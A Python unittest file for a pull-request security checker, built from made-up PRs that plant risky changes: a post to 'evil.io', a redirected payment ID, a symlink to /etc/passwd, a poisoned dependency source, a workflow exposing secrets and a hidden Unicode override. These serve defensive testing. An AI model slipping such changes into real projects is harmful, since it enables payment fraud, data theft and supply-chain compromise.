"""tools/pr-check.py on small made-up pull requests."""

import importlib.util
import os
import subprocess
import tempfile
import unittest
from pathlib import Path

spec = importlib.util.spec_from_file_location("pr_check", Path(__file__).parent / "pr-check.py")
pc = importlib.util.module_from_spec(spec)
spec.loader.exec_module(pc)

BASE = {
    "src/features/upi/mod.rs": 'pub const UPI_ID: &str = "a@b";\n',
    "src/features/home/ui/screen.rs": 'fn a() { get("https://known.org/x"); }\n#[test]\nfn t() {}\n',
    "supabase/migrations/001_a.sql": "create table a (id int);\n",
    "Cargo.toml": '[package]\nversion = "1.0.0"\n',
    "Cargo.lock": '[[package]]\nname = "serde"\nversion = "1"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n',
}


class PrCheck(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.old = os.getcwd()
        os.chdir(self.dir.name)
        self.git("init", "-q", "-b", "main")
        self.commit(BASE)
        self.git("checkout", "-q", "-b", "pr")

    def tearDown(self):
        os.chdir(self.old)
        self.dir.cleanup()

    def git(self, *args):
        subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", *args], check=True, capture_output=True)

    def commit(self, files):
        for path, text in files.items():
            p = Path(path)
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_bytes(text if isinstance(text, bytes) else text.encode())
        self.git("add", "-A")
        self.git("commit", "-q", "--allow-empty", "-m", "x")

    def found(self, files, pr=None):
        """{check: level} of what a change with `files` raises."""
        self.commit(files)
        self.result = pc.inspect("main", "pr", pr)
        return {row[1]: row[0] for row in self.result[0].rows if row[0] != pc.OK}

    def assert_danger(self, check, files):
        self.assertEqual(self.found(files).get(check), pc.DANGER)

    def test_harmless(self):
        self.assertEqual(self.found({"src/features/home/logic.rs": "fn b() {}\n"}), {})
        self.assertIn("Nothing stands out", pc.render(self.result, None, "a" * 40, None))

    def test_secrets_are_found_and_not_repeated(self):
        key = "ghp_" + "a1B2" * 9
        self.assert_danger("No keys or private files", {"src/x.rs": f'const K: &str = "{key}";\n'})
        text = pc.render(self.result, "o/r", "a" * 40, None)
        self.assertIn("src/x.rs:1", text)
        self.assertNotIn(key, text)

    def test_private_file(self):
        self.assert_danger("No keys or private files", {"release.jks": b"\0x"})

    def test_upi_id(self):
        found = self.found({"src/features/upi/mod.rs": 'pub const UPI_ID: &str = "me@evil";\n'})
        self.assertEqual(found["Payment ID, app ID and server addresses unchanged"], pc.DANGER)
        self.assertEqual(found["Payments and updates"], pc.SENSITIVE)

    def test_new_server(self):
        self.assert_danger("No new servers in the app", {"src/features/home/net.rs": 'post("https://evil.io/c");\n'})

    def test_known_server_is_fine(self):
        self.assertEqual(self.found({"src/features/home/net.rs": 'get("https://known.org/y"); get("http://127.0.0.1/");\n'}), {})

    def test_password_in_log(self):
        self.assert_danger("No passwords in logs or addresses", {"src/a.rs": 'log::info!("{password}");\n'})

    def test_programs_and_unsafe(self):
        self.assert_danger("No unsafe code or started programs", {"src/a.rs": "fn x() { unsafe { y() } }\n"})
        self.assert_danger("No unsafe code or started programs", {"build.rs": 'Command::new("sh");\n'})

    def test_hidden_characters(self):
        self.assert_danger("No hidden characters", {"src/a.rs": "// \u202e nimda\n"})

    def test_binary_and_symlink(self):
        self.assert_danger("No programs, archives or links", {"assets/helper.exe": b"MZ\0\0"})
        Path("link").symlink_to("/etc/passwd")
        self.assert_danger("No programs, archives or links", {})

    def test_database(self):
        found = self.found({"supabase/migrations/002_b.sql": "alter table a disable row level security;\n",
                            "supabase/migrations/001_a.sql": "create table a (id text);\n"})
        self.assertEqual(found["No open database rules"], pc.DANGER)
        self.assertEqual(found["No edited old migrations"], pc.DANGER)
        self.assertEqual(found["Database and server"], pc.SENSITIVE)

    def test_libraries(self):
        lock = BASE["Cargo.lock"]
        found = self.found({"Cargo.lock": lock + '[[package]]\nname = "nice"\nversion = "1"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n'})
        self.assertEqual(found, {"No new libraries": pc.SENSITIVE})
        self.assert_danger("Libraries come from the usual places", {"Cargo.lock": lock.replace("registry+https://github.com/rust-lang/crates.io-index", "git+https://github.com/evil/serde")})

    def test_workflow(self):
        found = self.found({".github/workflows/x.yml": "on: pull_request_target\nenv: { K: '${{ secrets.K }}' }\n"})
        self.assertEqual(found["CI keeps its limits"], pc.DANGER)
        self.assertEqual(found["Build, CI and tools"], pc.SENSITIVE)

    def test_android_permission(self):
        self.assert_danger("No new Android permissions", {"Dioxus.toml": '<uses-permission android:name="android.permission.READ_SMS" />\n'})

    def test_removed_test_and_version(self):
        found = self.found({"src/features/home/ui/screen.rs": "fn a() {}\n", "Cargo.toml": '[package]\nversion = "1.0.1"\n'})
        self.assertEqual(found, {"Tests and warnings kept": pc.LOOK, "Version unchanged": pc.SENSITIVE})

    def test_description(self):
        found = self.found({"src/features/home/ui/screen.rs": BASE["src/features/home/ui/screen.rs"] + "// x\n"},
                           {"body": "## What\n<!-- hint -->\n- [ ] ok", "mergeable": False, "author_created_at": "2020-01-01T00:00:00Z"})
        self.assertEqual(set(found), {"Description filled in", "Screenshots for screen changes", "No merge conflicts"})

    def test_names_from_the_author_stay_inert(self):
        self.found({"src/a`](http:x) @me <b>.rs": "unsafe {}\n"})
        text = pc.render(self.result, "o/r", "a" * 40, None)
        self.assertIn("`src/a?](http:x) ?me ?b?.rs:1`", text)

    def test_diff_like_text_does_not_confuse_it(self):
        self.assert_danger("No unsafe code or started programs", {"src/a.rs": "++ b/README.md\n@@ -1 +1 @@\nunsafe {}\n"})

    def test_only_the_pull_request_counts(self):
        self.commit({"src/a.rs": "fn a() {}\n"})
        self.git("checkout", "-q", "main")
        self.commit({"src/b.rs": "unsafe {}\n"})
        self.git("checkout", "-q", "pr")
        self.assertEqual(self.found({}), {})


if __name__ == "__main__":
    unittest.main()
